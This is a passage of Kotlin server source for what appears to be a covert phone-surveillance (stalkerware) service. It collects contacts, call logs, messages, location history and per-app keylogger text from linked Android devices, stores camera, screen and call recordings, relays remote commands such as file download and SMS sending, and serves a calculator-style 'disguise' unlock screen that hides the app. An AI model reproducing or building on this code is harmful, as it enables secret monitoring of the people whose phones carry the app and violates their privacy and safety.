                                                                """{"type":"LOCATION_HISTORY_NEW","deviceId":"$deviceId","entry":{"lat":$capturedLat,"lng":$capturedLng,"accuracy":$capturedAcc,"address":$addrJson,"street":$streetJson,"number":$numberJson,"neighborhood":$neighJson,"city":$cityJson,"state":$stateJson,"country":$countryJson,"timestamp":$now}}""",
                                                                deviceId
                                                            )
                                                        }
                                                    } catch (e: Exception) {
                                                        println("LocationHistory save error for $deviceId: ${e.message}")
                                                    }
                                                }
                                            }
                                        } else if (type == "LOG") {
                                            val msg = json["message"]?.jsonPrimitive?.content ?: ""
                                            // Save log into Database
                                            transaction {
                                                LogsTable.insert {
                                                    it[LogsTable.deviceId] = deviceId
                                                    it[message] = msg
                                                    it[logType] = "system"
                                                    it[timestamp] = System.currentTimeMillis()
                                                }
                                            }
                                        } else if (type == "CONTACTS") {
                                            val arr = runCatching { json["contacts"]?.jsonArray }.getOrNull()
                                            if (arr != null) {
                                                val now = System.currentTimeMillis()
                                                transaction {
                                                    ContactsTable.deleteWhere { ContactsTable.deviceId eq deviceId }
                                                    for (c in arr) {
                                                        val o = runCatching { c.jsonObject }.getOrNull() ?: continue
                                                        ContactsTable.insert {
                                                            it[ContactsTable.deviceId] = deviceId
                                                            it[ContactsTable.name]     = o["name"]?.jsonPrimitive?.content ?: ""
                                                            it[ContactsTable.phone]    = o["phone"]?.jsonPrimitive?.content ?: ""
                                                            it[ContactsTable.syncedAt] = now
                                                        }
                                                    }
                                                }
                                                broadcastToDashboards("""{"type":"CONTACTS","deviceId":"$deviceId","contacts":$arr}""", deviceId)
                                            }
                                        } else if (type == "CALL_LOG") {
                                            val arr = runCatching { json["calls"]?.jsonArray }.getOrNull()
                                            if (arr != null) {
                                                transaction {
                                                    for (c in arr) {
                                                        val o   = runCatching { c.jsonObject }.getOrNull() ?: continue
                                                        val ts  = o["timestamp"]?.jsonPrimitive?.longOrNull ?: System.currentTimeMillis()
                                                        val num = o["number"]?.jsonPrimitive?.content ?: ""
                                                        val exists = CallLogsTable.select {
                                                            (CallLogsTable.deviceId eq deviceId) and
                                                            (CallLogsTable.number eq num) and
                                                            (CallLogsTable.timestamp eq ts)
                                                        }.count() > 0
                                                        if (!exists) CallLogsTable.insert {
                                                            it[CallLogsTable.deviceId]  = deviceId
                                                            it[CallLogsTable.name]      = o["name"]?.jsonPrimitive?.content ?: ""
                                                            it[CallLogsTable.number]    = num
                                                            it[CallLogsTable.callType]  = o["type"]?.jsonPrimitive?.content ?: "incoming"
                                                            it[CallLogsTable.duration]  = o["duration"]?.jsonPrimitive?.intOrNull ?: 0
                                                            it[CallLogsTable.timestamp] = ts
                                                        }
                                                    }
                                                }
                                                broadcastToDashboards("""{"type":"CALL_LOG","deviceId":"$deviceId","calls":$arr}""", deviceId)
                                            }
                                        } else if (type == "KEYLOG_EVENT") {
                                            val keyText  = json["text"]?.jsonPrimitive?.content ?: ""
                                            val app      = json["app"]?.jsonPrimitive?.content ?: ""
                                            val appLabel = json["appLabel"]?.jsonPrimitive?.content ?: app
                                            val ts       = json["timestamp"]?.jsonPrimitive?.content?.toLongOrNull() ?: System.currentTimeMillis()
                                            if (keyText.isNotBlank()) {
                                                transaction {
                                                    KeylogTable.insert {
                                                        it[KeylogTable.deviceId]  = deviceId
                                                        it[KeylogTable.app]       = app
                                                        it[KeylogTable.appLabel]  = appLabel
                                                        it[KeylogTable.text]      = keyText
                                                        it[KeylogTable.timestamp] = ts
                                                    }
                                                }
                                                val ev = """{"type":"KEYLOG_EVENT","deviceId":"$deviceId","app":${Json.encodeToString(app)},"appLabel":${Json.encodeToString(appLabel)},"text":${Json.encodeToString(keyText)},"timestamp":$ts}"""
                                                broadcastToDashboards(ev, deviceId)
                                            }
                                        } else if (type == "LINK_DEVICE") {
                                            // Android app sends this when user enters the linkToken
                                            // while the WebSocket is already open — links device to
                                            // account without requiring a full reconnect.
                                            val token = json["linkToken"]?.jsonPrimitive?.content?.trim()
                                            if (!token.isNullOrBlank()) {
                                                val tokenOwner = transaction {
                                                    UsersTable.select { UsersTable.linkToken eq token }
                                                        .firstOrNull()?.get(UsersTable.id)
                                                }
                                                val existOwner = deviceOwnerCache[deviceId] ?: transaction {
                                                    DevicesTable.select { DevicesTable.id eq deviceId }
                                                        .firstOrNull()?.get(DevicesTable.ownerId)
                                                }
                                                if (tokenOwner != null) {
                                                    deviceOwnerCache[deviceId] = tokenOwner
                                                    transaction {
                                                        DevicesTable.update({ DevicesTable.id eq deviceId }) {
                                                            it[DevicesTable.ownerId] = tokenOwner
                                                        }
                                                    }
                                                    println("LINK_DEVICE: $deviceId linked to user $tokenOwner via in-band message (was: $existOwner)")
                                                    val devInfo = DeviceInfo(deviceId, model, battery, isCharging, isOnline = true, lastSeen = System.currentTimeMillis())
                                                    broadcastToDashboards(packetJson.encodeToString(DeviceConnectedPacket(device = devInfo)), deviceId)
                                                } else {
                                                    println("LINK_DEVICE: rejected for $deviceId (tokenOwner=$tokenOwner existOwner=$existOwner)")
                                                }
                                            }
                                        }

                                        // Relay JSON to the owner's dashboards (skip internal-only messages
                                        // and types already re-broadcast in enriched form above to avoid duplicates)
                                        if (type != "LINK_DEVICE" && type != "CONTACTS" && type != "CALL_LOG" && type != "KEYLOG_EVENT"
                                            && type != "SMS" && type != "WHATSAPP_MESSAGE" && type != "NEW_MESSAGE"
                                            && type != "MESSAGE" && type != "TELEMETRY") broadcastToDashboards(text, deviceId)
                                    } catch (e: Exception) {
                                        broadcastToDashboards(text, deviceId)
                                    }
                                } else {
                                    broadcastToDashboards(text, deviceId)
                                }
                            }
                            is Frame.Binary -> {
                                val binaryData = frame.readBytes()
                                broadcastBinaryToDashboards(binaryData, deviceId)
                            }
                            else -> {}
                        }
                    }
                } catch (e: ClosedReceiveChannelException) {
                    println("Device disconnected: $deviceId")
                } catch (e: Throwable) {
                    println("Device connection error ($deviceId): ${e.message}")
                } finally {
                    // Only clean up if THIS session is still the active one (not replaced by a reconnect)
                    val removed = deviceSessions.remove(deviceId, this)
                    if (removed) deviceConnectTimestamps.remove(deviceId)

                    if (removed) {
                        // Grace period: aguarda 60s antes de marcar offline.
                        // Blips de rede, Doze mode e reconexões rápidas não aparecem
                        // como "offline" no painel — o aparelho reconecta dentro da janela.
                        kotlinx.coroutines.delay(60_000L)

                        // Se o dispositivo reconectou durante a grace period, não faz nada.
                        if (!deviceSessions.containsKey(deviceId)) {
                            transaction {
                                DevicesTable.update({ DevicesTable.id eq deviceId }) {
                                    it[DevicesTable.isOnline] = false
                                    it[DevicesTable.lastSeen] = System.currentTimeMillis()
                                }
                                LogsTable.insert {
                                    it[LogsTable.deviceId] = deviceId
                                    it[message] = "Aparelho se desconectou do servidor."
                                    it[logType] = "error"
                                    it[timestamp] = System.currentTimeMillis()
                                }
                            }
                            broadcastToDashboards(packetJson.encodeToString(DeviceDisconnectedPacket(deviceId = deviceId)), deviceId)
                        } else {
                            println("Device $deviceId reconnected within grace period — skipping offline broadcast")
                        }
                    }
                }
            }

            // WebSocket connection for the Web Dashboard (requires auth token in query)
            webSocket("/ws/dashboard") {
                val wsToken = call.request.queryParameters["token"]?.trim()
                val userId: Int = if (!wsToken.isNullOrBlank()) {
                    transaction {
                        SessionsTable.select { SessionsTable.token eq wsToken }
                            .firstOrNull()
                            ?.takeIf { it[SessionsTable.expiresAt] > System.currentTimeMillis() }
                            ?.get(SessionsTable.userId)
                    } ?: 0
                } else 0

                dashboardSessions[this] = userId
                println("Dashboard connected (userId=$userId)")

                // Send only devices owned by this user — an unauthenticated connection
                // (userId == 0) must never see anyone's device roster.
                val list = if (userId <= 0) emptyList() else transaction {
                    DevicesTable.select { DevicesTable.ownerId eq userId }
                        .orderBy(DevicesTable.lastSeen, SortOrder.DESC)
                        .map {
                            DeviceInfo(
                                deviceId       = it[DevicesTable.id],
                                model          = it[DevicesTable.model],
                                battery        = it[DevicesTable.battery],
                                isCharging     = it[DevicesTable.isCharging],
                                isOnline       = it[DevicesTable.isOnline],
                                displayName    = it[DevicesTable.displayName],
                                isActive       = it[DevicesTable.isActive],
                                trialStartedAt = it[DevicesTable.trialStartedAt],
                                lastSeen       = it[DevicesTable.lastSeen],
                                avatarUrl      = it[DevicesTable.avatarUrl],
                                waitStartedAt  = it[DevicesTable.waitStartedAt]
                            )
                        }
                }
                // Also send subscription info alongside the device list
                val maxDevicesForUser = if (userId > 0) transaction {
                    UsersTable.select { UsersTable.id eq userId }.firstOrNull()?.get(UsersTable.maxDevices) ?: 1
                } else 1
                
                send(packetJson.encodeToString(DeviceListPacket(devices = list, maxDevices = maxDevicesForUser)))

                try {
                    for (frame in incoming) {
                        if (frame is Frame.Text) {
                            val text = frame.readText()
                            try {
                                val json = Json.parseToJsonElement(text).asObjectOrNull() ?: continue
                                val destDeviceId = json["deviceId"]?.jsonPrimitive?.content
                                val command = json["command"]?.jsonPrimitive?.content

                                if (destDeviceId != null) {
                                    // Verify the dashboard user owns this device before relaying any command.
                                    // Requires: an authenticated session, AND the device already has a
                                    // resolved owner, AND it matches this user — an unauthenticated
                                    // connection or an unlinked/other-owner device must never receive commands.
                                    val devOwner = deviceOwnerCache[destDeviceId] ?: transaction {
                                        DevicesTable.select { DevicesTable.id eq destDeviceId }.firstOrNull()?.get(DevicesTable.ownerId)
                                    }
                                    if (userId <= 0 || devOwner == null || devOwner != userId) {
                                        send(packetJson.encodeToString(ErrorPacket(message = "Acesso negado ao dispositivo $destDeviceId")))
                                        continue
                                    }

                                    if (command == "SEND_MESSAGE") {
                                        val msgContent = json["message"]?.jsonPrimitive?.content ?: ""
                                        val msgAddress = json["address"]?.jsonPrimitive?.content ?: ""
                                        if (msgContent.isNotBlank()) {
                                            val now = System.currentTimeMillis()
                                            val savedId = transaction {
                                                MessagesTable.insert {
                                                    it[deviceId] = destDeviceId
                                                    it[direction] = "out"
                                                    it[MessagesTable.address] = msgAddress
                                                    it[MessagesTable.name] = msgAddress
                                                    it[content] = msgContent
                                                    it[MessagesTable.origin] = "sms"
                                                    it[timestamp] = now
                                                } get MessagesTable.id
                                            }
                                            // Relay to device
                                            deviceSessions[destDeviceId]?.send(Frame.Text(text))
                                            // Echo only to the owner's dashboards
                                            val event = """{"type":"NEW_MESSAGE","deviceId":"$destDeviceId","direction":"out","address":${Json.encodeToString(msgAddress)},"name":${Json.encodeToString(msgAddress)},"content":${Json.encodeToString(msgContent)},"source":"sms","timestamp":$now,"id":$savedId}"""
                                            broadcastToDashboards(event, destDeviceId)
                                        }
                                    } else {
                                        val devSession = deviceSessions[destDeviceId]
                                        if (devSession != null) {
                                            try {
                                                devSession.send(Frame.Text(text))
                                            } catch (e: Exception) {
                                                // WebSocket just closed — treat as offline
                                                deviceSessions.remove(destDeviceId)
                                                if (command == "DOWNLOAD_FILE") {
                                                    val filePath = json["path"]?.jsonPrimitive?.content ?: ""
                                                    send(Frame.Text("""{"type":"FILE_UPLOAD_ERROR","deviceId":${Json.encodeToString(destDeviceId)},"path":${Json.encodeToString(filePath)},"error":"Dispositivo desconectado"}"""))
                                                }
                                            }
                                        } else {
                                            // For file-related commands, send a typed error so the
                                            // dashboard can clear the preview spinner immediately.
                                            if (command == "DOWNLOAD_FILE") {
                                                val filePath = json["path"]?.jsonPrimitive?.content ?: ""
                                                send(Frame.Text("""{"type":"FILE_UPLOAD_ERROR","deviceId":${Json.encodeToString(destDeviceId)},"path":${Json.encodeToString(filePath)},"error":"Dispositivo offline"}"""))
                                            } else {
                                                send(packetJson.encodeToString(ErrorPacket(message = "Device $destDeviceId is offline")))
                                            }
                                        }
                                    }
                                }
                            } catch (e: Exception) {
                                println("Error relaying command from dashboard: ${e.message}")
                            }
                        }
                    }
                } catch (e: ClosedReceiveChannelException) {
                    println("Dashboard disconnected")
                } catch (e: Throwable) {
                    println("Dashboard error: ${e.message}")
                } finally {
                    dashboardSessions.remove(this)
                }
            }

            // ── Device Management ─────────────────────────────────────────────

            // User subscription info + device slot status
            get("/api/user/subscription") {
                val userId = getSessionUserId(call) ?: return@get call.respond(
                    io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val maxDevices = transaction {
                    UsersTable.select { UsersTable.id eq userId }.firstOrNull()?.get(UsersTable.maxDevices) ?: 1
                }
                val devRows = transaction {
                    DevicesTable.select { DevicesTable.ownerId eq userId }
                        .orderBy(DevicesTable.lastSeen, SortOrder.DESC)
                        .map { row ->
                            mapOf(
                                "deviceId"       to row[DevicesTable.id],
                                "model"          to row[DevicesTable.model],
                                "displayName"    to row[DevicesTable.displayName],
                                "isActive"       to row[DevicesTable.isActive],
                                "isOnline"       to row[DevicesTable.isOnline],
                                "trialStartedAt" to row[DevicesTable.trialStartedAt],
                                "lastSeen"       to row[DevicesTable.lastSeen]
                            )
                        }
                }
                val activeCount = devRows.count { it["isActive"] == true }
                call.respond(mapOf("maxDevices" to maxDevices, "activeCount" to activeCount,
                    "totalDevices" to devRows.size, "devices" to devRows))
            }

            // Cloud Storage — per-device storage breakdown for the authenticated user
            get("/api/storage") {
                val userId = getSessionUserId(call) ?: return@get call.respond(
                    HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))

                data class DevRow(val deviceId: String, val model: String, val displayName: String, val isOnline: Boolean)

                val devices = transaction {
                    DevicesTable.select { DevicesTable.ownerId eq userId }
                        .map { row -> DevRow(
                            deviceId    = row[DevicesTable.id],
                            model       = row[DevicesTable.model],
                            displayName = row[DevicesTable.displayName],
                            isOnline    = row[DevicesTable.isOnline]
                        )}
                }

                val mediaTypes = listOf("photos", "audio", "screenshots", "screen-recordings", "camera-recordings", "call-recordings")

                // Build typed JSON directly — kotlinx.serialization cannot serialize Map<String,Any>
                val devicesJson = buildJsonArray {
                    for (dev in devices) {
                        val categories = mutableMapOf<String, Long>()
                        var totalBytes = 0L

                        val client = s3Client
                        if (client != null) {
                            try {
                                for (t in mediaTypes) {
                                    val prefix = "uploads/${dev.deviceId}/$t/"
                                    var continuationToken: String? = null
                                    var typeBytes = 0L
                                    do {
                                        val reqBuilder = ListObjectsV2Request.builder()
                                            .bucket(r2BucketName).prefix(prefix)
                                        if (continuationToken != null) reqBuilder.continuationToken(continuationToken)
                                        val resp = client.listObjectsV2(reqBuilder.build())
                                        resp.contents().forEach { typeBytes += it.size() }
                                        continuationToken = if (resp.isTruncated == true) resp.nextContinuationToken() else null
                                    } while (continuationToken != null)
                                    categories[t] = typeBytes
                                    totalBytes += typeBytes
                                }
                            } catch (e: Exception) {
                                println("R2 STORAGE: Failed to calculate storage for ${dev.deviceId}: ${e.message}")
                            }
                        } else {
                            for (t in mediaTypes) {
                                try {
                                    val dir = java.io.File("uploads/${dev.deviceId}/$t")
                                    val typeBytes = if (dir.exists() && dir.isDirectory)
                                        dir.walkTopDown().filter { it.isFile }.sumOf { it.length() }
                                    else 0L
                                    categories[t] = typeBytes
                                    totalBytes += typeBytes
                                } catch (_: Exception) {}
                            }
                        }

                        addJsonObject {
                            put("deviceId",    dev.deviceId)
                            put("model",       dev.model)
                            put("displayName", dev.displayName)
                            put("isOnline",    dev.isOnline)
                            put("totalBytes",  totalBytes)
                            putJsonObject("categories") {
                                categories.forEach { (k, v) -> put(k, v) }
                            }
                        }
                    }
                }

                call.respondText(
                    buildJsonObject { put("devices", devicesJson) }.toString(),
                    io.ktor.http.ContentType.Application.Json
                )
            }

            // Delete a device (owner only)
            delete("/api/devices/{id}") {
                val userId = getSessionUserId(call) ?: return@delete call.respond(
                    io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceId = call.parameters["id"] ?: return@delete call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID obrigatório"))
                if (!isSafeId(deviceId)) return@delete call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID inválido"))

                val ownerId = transaction {
                    DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId)
                }
                if (ownerId == null || ownerId != userId) return@delete call.respond(
                    io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso negado"))

                // Disconnect live WS session before deleting
                deviceSessions[deviceId]?.let { ws ->
                    try { ws.close(CloseReason(CloseReason.Codes.NORMAL, "Device deleted by owner")) } catch (_: Exception) {}
                }
                // Broadcast removal BEFORE cache/DB cleanup so owner lookup still resolves
                broadcastToDashboards(packetJson.encodeToString(DeviceDisconnectedPacket(deviceId = deviceId)), deviceId)

                deviceSessions.remove(deviceId)
                deviceOwnerCache.remove(deviceId)

                // ── Permanent deletion: wipe ALL data linked to this device ──────────
                transaction {
                    // 1. Register as banned so reconnections are rejected immediately
                    BannedDevicesTable.upsert {
                        it[BannedDevicesTable.deviceId]  = deviceId
                        it[BannedDevicesTable.deletedAt] = System.currentTimeMillis()
                    }
                    // 2. Delete from every table that stores device data
                    MessagesTable.deleteWhere        { MessagesTable.deviceId eq deviceId }
                    ContactsTable.deleteWhere        { ContactsTable.deviceId eq deviceId }
                    CallLogsTable.deleteWhere        { CallLogsTable.deviceId eq deviceId }
                    KeylogTable.deleteWhere          { KeylogTable.deviceId eq deviceId }
                    TelemetryTable.deleteWhere       { TelemetryTable.deviceId eq deviceId }
                    LocationHistoryTable.deleteWhere { LocationHistoryTable.deviceId eq deviceId }
                    LogsTable.deleteWhere            { LogsTable.deviceId eq deviceId }
                    DevicesTable.deleteWhere         { DevicesTable.id eq deviceId }
                }
                // Add to in-memory set so any concurrent/future WS connection is rejected instantly
                bannedDeviceIds.add(deviceId)

                // Clean up R2 / local storage files for the deleted device
                val s3 = s3Client
                if (s3 != null) {
                    try {
                        deleteDeviceR2Files(s3, deviceId)
                        println("R2: Todos os arquivos do dispositivo $deviceId removidos do R2")
                    } catch (e: Exception) {
                        println("R2: Failed to clean up storage for deleted device $deviceId: ${e.message}")
                    }
                } else {
                    val uploadDir = java.io.File("uploads/$deviceId")
                    if (uploadDir.exists()) uploadDir.deleteRecursively()
                }

                println("DEVICE DELETED: $deviceId — all data wiped and device banned from re-registration")
                call.respondText(
                    """{"ok":true}""",
                    io.ktor.http.ContentType.Application.Json
                )
            }

            // Rename a device (set displayName)
            patch("/api/devices/{id}/rename") {
                val userId = getSessionUserId(call) ?: return@patch call.respond(
                    io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceId = call.parameters["id"] ?: return@patch call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID obrigatório"))
                if (!isSafeId(deviceId)) return@patch call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID inválido"))
                val body = call.receiveText()
                val json = Json.parseToJsonElement(body).jsonObject
                val newName = json["displayName"]?.jsonPrimitive?.content?.trim()?.take(150) ?: ""
                val ownerId = transaction {
                    DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId)
                }
                if (ownerId == null || ownerId != userId) return@patch call.respond(
                    io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso negado"))
                transaction {
                    DevicesTable.update({ DevicesTable.id eq deviceId }) {
                        it[DevicesTable.displayName] = newName
                    }
                }
                call.respond(mapOf("ok" to true, "displayName" to newName))
            }

            // Upload/replace device avatar
            post("/api/devices/{id}/avatar") {
                val userId = getSessionUserId(call) ?: return@post call.respond(
                    io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceId = call.parameters["id"] ?: return@post call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID obrigatório"))
                if (!isSafeId(deviceId)) return@post call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID inválido"))
                val ownerId = transaction {
                    DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId)
                }
                if (ownerId == null || ownerId != userId) return@post call.respond(
                    io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso negado"))

                val multipart = call.receiveMultipart()
                var savedUrl = ""
                multipart.forEachPart { part ->
                    if (part is io.ktor.http.content.PartData.FileItem && part.name == "avatar") {
                        val bytes = part.streamProvider().readBytes()
                        if (bytes.size > 2 * 1024 * 1024) {
                            part.dispose()
                            return@forEachPart
                        }
                        val ext = when {
                            bytes.size >= 3 && bytes[0] == 0xFF.toByte() && bytes[1] == 0xD8.toByte() -> "jpg"
                            bytes.size >= 8 && bytes.slice(0..3) == listOf<Byte>(0x89.toByte(), 0x50, 0x4E, 0x47) -> "png"
                            else -> "jpg"
                        }
                        val fileName = "avatar_${deviceId}.$ext"
                        val avatarDir = java.io.File("uploads/avatars").apply { mkdirs() }
                        val file = java.io.File(avatarDir, fileName)
                        file.writeBytes(bytes)
                        savedUrl = "/uploads/avatars/$fileName"
                    }
                    part.dispose()
                }
                if (savedUrl.isNotEmpty()) {
                    transaction {
                        DevicesTable.update({ DevicesTable.id eq deviceId }) {
                            it[DevicesTable.avatarUrl] = savedUrl
                        }
                    }
                    call.respond(mapOf("ok" to true, "avatarUrl" to savedUrl))
                } else {
                    call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Nenhuma imagem enviada"))
                }
            }

            // Remove device avatar
            delete("/api/devices/{id}/avatar") {
                val userId = getSessionUserId(call) ?: return@delete call.respond(
                    io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceId = call.parameters["id"] ?: return@delete call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID obrigatório"))
                if (!isSafeId(deviceId)) return@delete call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID inválido"))
                val ownerId = transaction {
                    DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId)
                }
                if (ownerId == null || ownerId != userId) return@delete call.respond(
                    io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso negado"))
                transaction {
                    DevicesTable.update({ DevicesTable.id eq deviceId }) {
                        it[DevicesTable.avatarUrl] = ""
                    }
                }
                call.respond(mapOf("ok" to true))
            }

            // Serve avatar files
            get("/uploads/avatars/{name}") {
                val name = call.parameters["name"] ?: return@get call.respond(io.ktor.http.HttpStatusCode.NotFound)
                val safeName = name.replace(Regex("[^a-zA-Z0-9._-]"), "")
                val file = java.io.File("uploads/avatars/$safeName")
                if (!file.exists()) return@get call.respond(io.ktor.http.HttpStatusCode.NotFound)
                call.respondFile(file)
            }

            // Activate a device within the user's plan slot limit.
            // Body: { "swapDeviceId": "..." } to deactivate another device simultaneously.
            post("/api/devices/{id}/activate") {
                val userId = getSessionUserId(call) ?: return@post call.respond(
                    io.ktor.http.HttpStatusCode.Unauthorized, mapOf("error" to "Não autenticado"))
                val deviceId = call.parameters["id"] ?: return@post call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID obrigatório"))
                if (!isSafeId(deviceId)) return@post call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "Device ID inválido"))

                val body = runCatching { call.receive<Map<String, String>>() }.getOrDefault(emptyMap())
                val swapId = body["swapDeviceId"]?.takeIf { it.isNotBlank() }

                val ownerId = transaction {
                    DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId)
                }
                if (ownerId == null || ownerId != userId) return@post call.respond(
                    io.ktor.http.HttpStatusCode.Forbidden, mapOf("error" to "Acesso negado"))

                val maxDevices = transaction {
                    UsersTable.select { UsersTable.id eq userId }.firstOrNull()?.get(UsersTable.maxDevices) ?: 1
                }
                val currentlyActive = transaction {
                    DevicesTable.select {
                        (DevicesTable.ownerId eq userId) and (DevicesTable.isActive eq true) and (DevicesTable.id neq deviceId)
                    }.count()
                }

                if (currentlyActive >= maxDevices && swapId == null) {
                    return@post call.respond(io.ktor.http.HttpStatusCode.Conflict, mapOf(
                        "error" to "Limite de ${maxDevices} aparelho(s) atingido. Informe swapDeviceId para trocar.",
                        "maxDevices" to maxDevices, "activeCount" to currentlyActive))
                }

                val nowMs = System.currentTimeMillis()
                transaction {
                    if (swapId != null) {
                        // Deactivated device enters 48h waiting period (not trial)
                        DevicesTable.update({ (DevicesTable.id eq swapId) and (DevicesTable.ownerId eq userId) }) {
                            it[DevicesTable.isActive]      = false
                            it[DevicesTable.trialStartedAt] = null
                            it[DevicesTable.waitStartedAt]  = nowMs
                        }
                    }
                    DevicesTable.update({ (DevicesTable.id eq deviceId) and (DevicesTable.ownerId eq userId) }) {
                        it[DevicesTable.isActive]      = true
                        it[DevicesTable.trialStartedAt] = null
                        it[DevicesTable.waitStartedAt]  = null
                    }
                }

                val updatedList = transaction {
                    DevicesTable.select { DevicesTable.ownerId eq userId }
                        .orderBy(DevicesTable.lastSeen, SortOrder.DESC)
                        .map {
                            DeviceInfo(it[DevicesTable.id], it[DevicesTable.model], it[DevicesTable.battery],
                                it[DevicesTable.isCharging], it[DevicesTable.isOnline],
                                it[DevicesTable.displayName], it[DevicesTable.isActive], it[DevicesTable.trialStartedAt],
                                it[DevicesTable.lastSeen], it[DevicesTable.avatarUrl], it[DevicesTable.waitStartedAt])
                        }
                }
                broadcastToUserId(packetJson.encodeToString(DeviceListPacket(devices = updatedList, maxDevices = maxDevices)), userId)
                call.respond(mapOf("ok" to true))
            }

            // ── Disguise config (AuthGate screen appearance) ──────────────────
            // Public: app fetches this without auth to render the unlock screen
            get("/api/disguise-config") {
                val stored = transaction {
                    DisguiseConfigTable.select { DisguiseConfigTable.id eq 1 }
                        .firstOrNull()?.get(DisguiseConfigTable.configJson)
                        ?: DEFAULT_DISGUISE_CONFIG
                }
                // Ensure calcUnlockCode is always present (backward compat with old records)
                val json = if ("\"calcUnlockCode\"" !in stored) {
                    stored.trimEnd().trimEnd('}').trimEnd() + ""","calcUnlockCode":"190"}"""
                } else { stored }
                call.respondText(json, io.ktor.http.ContentType.Application.Json)
            }

            // Admin: read disguise config
            get("/api/admin/disguise-config") {
                if (assertLandingAdmin(call) == null) return@get
                val json = transaction {
                    DisguiseConfigTable.select { DisguiseConfigTable.id eq 1 }
                        .firstOrNull()?.get(DisguiseConfigTable.configJson)
                        ?: DEFAULT_DISGUISE_CONFIG
                }
                call.respondText(json, io.ktor.http.ContentType.Application.Json)
            }

            // Admin: save disguise config
            put("/api/admin/disguise-config") {
                if (assertLandingAdmin(call) == null) return@put
                val body = call.receiveText()
                // Basic JSON validation
                runCatching { kotlinx.serialization.json.Json.parseToJsonElement(body) }.getOrNull()
                    ?: return@put call.respond(io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "JSON inválido"))
                transaction {
                    val existing = DisguiseConfigTable.select { DisguiseConfigTable.id eq 1 }.count()
                    if (existing == 0L) {
                        DisguiseConfigTable.insert {
                            it[id] = 1; it[configJson] = body; it[updatedAt] = System.currentTimeMillis()
                        }
                    } else {
                        DisguiseConfigTable.update({ DisguiseConfigTable.id eq 1 }) {
                            it[configJson] = body; it[updatedAt] = System.currentTimeMillis()
                        }
                    }
                }
                call.respond(mapOf("ok" to true))
            }

            // Admin: list all users
            get("/api/admin/users") {
                if (assertLandingAdmin(call) == null) return@get
                val users = transaction {
                    UsersTable.selectAll().orderBy(UsersTable.createdAt, SortOrder.DESC).map {
                        mapOf("id" to it[UsersTable.id], "email" to it[UsersTable.email],
                            "username" to it[UsersTable.username], "maxDevices" to it[UsersTable.maxDevices],
                            "createdAt" to it[UsersTable.createdAt])
                    }
                }
                call.respond(users)
            }

            // Admin: update a user's device slot limit
            patch("/api/admin/users/{id}/max-devices") {
                if (assertLandingAdmin(call) == null) return@patch
                val targetId = call.parameters["id"]?.toIntOrNull() ?: return@patch call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "User ID inválido"))
                val body = call.receive<Map<String, Int>>()
                val newMax = (body["maxDevices"] ?: return@patch call.respond(
                    io.ktor.http.HttpStatusCode.BadRequest, mapOf("error" to "maxDevices obrigatório")))
                    .coerceIn(0, 100)
                val updated = transaction {
                    UsersTable.update({ UsersTable.id eq targetId }) { it[UsersTable.maxDevices] = newMax }
                }
                if (updated == 0) call.respond(io.ktor.http.HttpStatusCode.NotFound, mapOf("error" to "Usuário não encontrado"))
                else call.respond(mapOf("ok" to true, "maxDevices" to newMax))
            }

            // ── Monetization & SuperAdmin routes ──────────────────────────────
            subscriptionRoutes()
            superAdminRoutes()

            // Serve static dashboard files (last — more specific routes match first)
            staticFiles("/", File("server/src/main/resources/static"), index = "index.html")
        }
    }.start(wait = true)
}

// Broadcast only to the dashboard(s) that own the given device
suspend fun broadcastToDashboards(event: String, deviceId: String? = null) {
    val ownerId = if (deviceId != null) {
        deviceOwnerCache[deviceId] ?: transaction {
            DevicesTable.select { DevicesTable.id eq deviceId }.firstOrNull()?.get(DevicesTable.ownerId)
        }?.also { id -> if (deviceId != null) deviceOwnerCache[deviceId] = id }
    } else null
    for ((dash, userId) in dashboardSessions) {
        val canReceive = when {
            userId == 0 -> ownerId == null        // unauthenticated: only see unlinked devices
            ownerId == null -> false               // device not linked yet: nobody sees it
            else -> userId == ownerId              // authenticated: only their own devices
        }
        if (canReceive) {
            try { dash.send(Frame.Text(event)) }
            catch (e: Exception) { dashboardSessions.remove(dash) }
        }
    }
}

// Broadcast an event directly to all open dashboard sessions for a specific userId
suspend fun broadcastToUserId(event: String, targetUserId: Int) {
    for ((dash, uid) in dashboardSessions) {
        if (uid == targetUserId) {
            try { dash.send(Frame.Text(event)) }
            catch (e: Exception) { dashboardSessions.remove(dash) }
        }
    }
}

// Broadcast binary screen frame only to dashboards belonging to device owner

// Broadcast binary screen/camera frame only to the device owner's dashboards
